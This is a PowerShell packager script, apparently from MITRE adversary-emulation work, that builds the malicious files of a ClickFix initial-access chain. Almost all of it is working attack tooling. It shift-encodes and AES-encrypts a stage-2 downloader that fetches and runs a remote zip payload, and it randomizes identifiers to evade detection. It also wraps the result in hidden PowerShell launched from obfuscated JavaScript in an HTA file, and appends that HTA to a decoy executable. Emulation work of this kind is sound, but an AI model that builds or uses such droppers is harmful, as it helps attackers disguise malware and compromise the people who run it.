 # ---------------------------------------------------------------------------
 # packager.ps1 - Packages the malicious scripts used as part of the ClickFix
 #                initial access chain.

 # Copyright 2020-2026 MITRE. Approved for public release. Document number 26-2680.
# Licensed under the Apache License, Version 2.0 (the 'License'); you may not use this file except in compliance with the License. You may obtain a copy of the License at

# http://www.apache.org/licenses/LICENSE-2.0

# Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an 'AS IS' BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

 # This project makes use of ATT&CK®
 # ATT&CK Terms of Use - https://attack.mitre.org/resources/terms-of-use/ 
 
 # Usage: powershell -file packager.ps1 
 #                              -PshRunnerScript SCRIPT_FILE 
 #                              -PshEncTemplate ENCRYPTED_PSH_SCRIPT_TEMPLATE
 #                              -OutputDir OUTPUT_DIRECTORY
 #                              [-HtaTemplate HTA_TEMPLATE]
 #                              [-DecoyHtaExe DECOY_HTA_EXECUTABLE]
 #                              [-PayloadUrl PAYLOAD_URL]
 
 # --------------------------------------------------------------------------- 

<#
.Description

Packages the malicious scripts used as part of the ClickFix
initial access chain.

Produces an obfuscated stage 1 and stage 2 PowerShell scripts,
an obfuscated HTA file with obfuscated Javascript, and a copy of the provided
decoy executable with the HTA contents appended to it.

.Parameter PshRunnerScript

Stage 2 PowerShell script that downloads and executes the payload.

.Parameter PshEncTemplate

PowerShell template file that will be populated with the stage 1 PowerShell script.

.Parameter HtaTemplate

HTA template file that will be populated with obfuscated JavaScript that will
execute the stage 1 PowerShell runner script.

.Parameter DecoyHtaExe

(Preferably legitimate) executable to append the HTA contents to.

.Parameter PayloadUrl

URL for final zip payload to download and extract. E.g. "https://10.100.0.70/files/X12.zip"

.Parameter OutputDir

Output directory name
#>
Param(
    [Parameter(Mandatory=$true)][String]$PshRunnerScript,
    [Parameter(Mandatory=$true)][String]$PshEncTemplate,
    [Parameter(Mandatory=$false)][String]$HtaTemplate,
    [Parameter(Mandatory=$false)][String]$DecoyHtaExe,
    [Parameter(Mandatory=$true)][String]$PayloadUrl,
    [Parameter(Mandatory=$true)][String]$OutputDir
)

$LetterSet = (65..90) + (97..122);

# Encodes input and returns a string representation of the PowerShell
# array containing the encoded int values.
function Shift-Encode([Int]$key, [string]$toencode) {
    $encoded=[char[]]($toencode) | %{ ($_ -as [Int]) + [Int]$key };
    return "@(" + $($encoded -join ',') + ")";
}

# Generates random tokens to replace variables and function names
function RandomizeTokens([string]$InputText, [int]$MinTokenLen, [int]$MaxTokenLen, [string[]]$ToTokenize) {
    $curr = $InputText;
    $TokenSet = New-Object System.Collections.Generic.HashSet[string];
    $TokensToObf | %{
        $RandomTokenLength = $(Get-Random -Minimum $MinTokenLen -Maximum $MaxTokenLen);
        # Chance of name collision is small, but better safe than sorry
        do {
            $RandomToken = ($LetterSet | Get-Random -Count $RandomTokenLength | %{ [char]$_ }) -join '';
        } while ($TokenSet.Contains($RandomToken));
        $TokenSet.Add($RandomToken) | Out-Null;
        $curr = $curr.Replace("$_", "$RandomToken");
    };
    return $curr;
}

# Returns a hash map that maps each unique character in the input to a randomly
# generated variable name, and also returns JavaScript code text that assigns each
# variable to the corresponding char code (int)
function GenerateDecodeTableAndCode([string]$InputJS) {
    $RetTable = @{};
    $DecodeCode = '';
    $VariableSet = New-Object System.Collections.Generic.HashSet[string];
    
    [char[]]$InputJS | %{
        if (-not $RetTable.ContainsKey($_)) {
            # Generate random 4-letter variable names
            do {
                $RandomToken = ($LetterSet | Get-Random -Count 4 | %{ [char]$_ }) -join '';
            } while ($VariableSet.Contains($RandomToken));
            $VariableSet.Add($RandomToken) | Out-Null;
            $RetTable.Add($_, $RandomToken);
            $CharCode = $_ -as [Int];
            $DecodeCode += "${RandomToken}=${CharCode};";
        }
    };

    return $RetTable, $DecodeCode;
}

Write-Host "[ClickFix Packager] Base output directory: $OutputDir";
mkdir "$OutputDir" -force;

# Obfuscate certain runner script components using a randomly generated shift cipher key
$ShiftKey = $(Get-Random -Minimum 5000 -Maximum 9500);
Write-Host "[ClickFix Packager] Generated random shift cipher key for runner script: $ShiftKey";
$StringsToObf = @{
    "{CIPHER_KEY_PLACEHOLDER}" = [string]$ShiftKey;
    "{ENCODED_URL_PLACEHOLDER}" = Shift-Encode $ShiftKey "$PayloadUrl";
    "{ENCODED_NETWEBCLIENT_PLACEHOLDER}" = Shift-Encode $ShiftKey "Net.WebClient";
    "{INSTALLER_ARG_PLACEHOLDER}" = Shift-Encode $ShiftKey "run";
}

# Populate runner script template
$PshRunnerScriptText = (Get-Content "$PshRunnerScript" | ?{
    # Remove lines starting with comments
    -not $_.TrimStart().StartsWith("#")
}) -join "`r`n";
foreach ($placeholder in $StringsToObf.Keys) {
    $PshRunnerScriptText = $PshRunnerScriptText.Replace("$placeholder", "$($StringsToObf.$placeholder)")
}

# Obfuscate variables and function names in runner script
$TokensToObf = @(
    "Extract-Exec",
    "path_to_extract",
    "tmp_path_ee",
    "zip_archive",
    "first_elem",
    "final_elem_path",
    "Decode-Helper",
    "encoded_input",
    "decoder_key",
    "decode_result",
    "Download-Payload",
    "download_url",
    "web_client",
    "tmp_path",
    "payload_path",
    "main_func",
    "payload_data",
    "final_elem_arg"
);
$PshRunnerScriptText = $(RandomizeTokens $PshRunnerScriptText 4 7 $TokensToObf);

Write-Host "[ClickFix Packager] Obfuscated runner script: $PshRunnerScript";

# Save obfuscated runner script
$ObfuscatedRunnerPath = Join-Path "$OutputDir" "obfuscated_runner.ps1";
$PshRunnerScriptText | Out-File -FilePath "$ObfuscatedRunnerPath";
Write-Host "[ClickFix Packager] Wrote obfuscated runner script to: $ObfuscatedRunnerPath";

# Encrypt and embed runner script into encrypted runner template
Write-Host "[ClickFix Packager] Packaging encrypted runner template: $PshEncTemplate";

# Generate random key and IV and encrypt script
$AesObj = [System.Security.Cryptography.Aes]::Create();
$AesObj.GenerateIV();
$AesObj.GenerateKey();
$KeyStr = ($AesObj.key | %{$_.ToString("X2")}) -join '';
$IVStr = ($AesObj.iv | %{$_.ToString("X2")}) -join '';
Write-Host "[ClickFix Packager] Generated random 256-bit AES key: $KeyStr";
Write-Host "[ClickFix Packager] Generated random AES IV: $IVStr";

$AesEncryptor = $AesObj.CreateEncryptor();
$Plaintext = "iex" + $PshRunnerScriptText;
$PlaintextBytes = [System.Text.Encoding]::UTF8.GetBytes($Plaintext);
$encrypted = $AesEncryptor.TransformFinalBlock($PlaintextBytes, 0, $PlaintextBytes.Length);
$AesEncryptor.Dispose();
$EncHexStr = ($encrypted | %{$_.ToString("X2")}) -join '';

# Fill in encrypted script template placeholders
$PshEncScriptText = (Get-Content "$PshEncTemplate" | ?{
    # Remove lines starting with comments
    -not $_.TrimStart().StartsWith("#")
}) -join "`r`n";
$PshEncScriptText = $PshEncScriptText.Replace("{CIPHERTEXT_HEX_PLACEHOLDER}", "$EncHexStr");
$PshEncScriptText = $PshEncScriptText.Replace("{KEY_HEX_PLACEHOLDER}", "$KeyStr");
$PshEncScriptText = $PshEncScriptText.Replace("{IV_HEX_PLACEHOLDER}", "$IVStr");

# Obfuscate variable and function names
$TokensToObf = @(
    "StringToHex_func",
    "ciphertext_var",
    "aes_var",
    "aes_decryptor_var",
    "decrypted_var",
    "aes_decryptor_var",
    "toconvert_var",
    "plaintext_var"
);
$PshEncScriptText = $(RandomizeTokens $PshEncScriptText 6 12 $TokensToObf);

# Save encrypted runner script
$PshEncScriptPath = Join-Path "$OutputDir" "encrypted_runner.ps1";
$PshEncScriptText | Out-File -FilePath "$PshEncScriptPath";
Write-Host "[ClickFix Packager] Wrote encrypted script to: $PshEncScriptPath";

if (-not $PSBoundParameters.ContainsKey('HtaTemplate')) {
    Write-Host "[ClickFix Packager] HtaTemplate arg not provided. Skipping remainder of packaging.";
    Exit;
}
if (-not $PSBoundParameters.ContainsKey('DecoyHtaExe')) {
    Write-Host "[ClickFix Packager] DecoyHtaExe arg not provided. Skipping remainder of packaging.";
    Exit;
}

# Prepare Javascript contents
Write-Host "[ClickFix Packager] Preparing Javascript runner";
$SingleLinePsh = $PshEncScriptText.Replace("`r", '');
$SingleLinePsh = $SingleLinePsh.Replace("`n", '');
$BaseJS = 'var runner = new ActiveXObject("WScript.Shell"); runner.run("powershell.exe -w 1 -ep Unrestricted -nop ' + $SingleLinePsh + '", 0, true);';

# Save Base JS
$BaseJSPath = Join-Path "$OutputDir" "runner.js";
$BaseJS | Out-File -FilePath "$BaseJSPath";
Write-Host "[ClickFix Packager] Wrote base JavaScript runner to: $BaseJSPath";

# Obfuscate JS
$DecodeTable, $DecoderText = GenerateDecodeTableAndCode "$BaseJS";
$JSWrapperList = ([char[]]$BaseJS | %{
    # Replace each char with corresponding variable name
    $DecodeTable[$_];
}) -join ',';

# Fill in HTA template with obfuscated JS
Write-Host "[ClickFix Packager] Packaging HTA template: $HtaTemplate";
$HtaTemplateText = (Get-Content "$HtaTemplate" | ?{
    # Remove lines starting with comments
    -not $_.TrimStart().StartsWith("//")
}) -join "`r`n";

$HtaTemplateText = $HtaTemplateText.Replace("{DECODE_TABLE_PLACEHOLDER}", "$DecoderText");
$HtaTemplateText = $HtaTemplateText.Replace("{OBFUSCATED_JS_PLACEHOLDER}", "$JSWrapperList");

# Save HTA file
$HtaPath = Join-Path "$OutputDir" "jsrunner.hta";
$HtaTemplateText | Out-File -FilePath "$HtaPath";
Write-Host "[ClickFix Packager] Wrote HTA file to: $HtaPath";

# Append HTA to decoy binary
$BinaryHash = (Get-FileHash "$DecoyHtaExe").Hash;
Write-Host "[ClickFix Packager] Appending HTA to decoy binary: $DecoyHtaExe with SHA256 hash: $BinaryHash";
$HtaWithBinaryPath = Join-Path "$OutputDir" "binarywithhta.exe";
cp -force "$DecoyHtaExe" "$HtaWithBinaryPath";
$HtaTemplateText | Out-File "$HtaWithBinaryPath" -Append;
Write-Host "[ClickFix Packager] Appended HTA to decoy binary: $DecoyHtaExe";
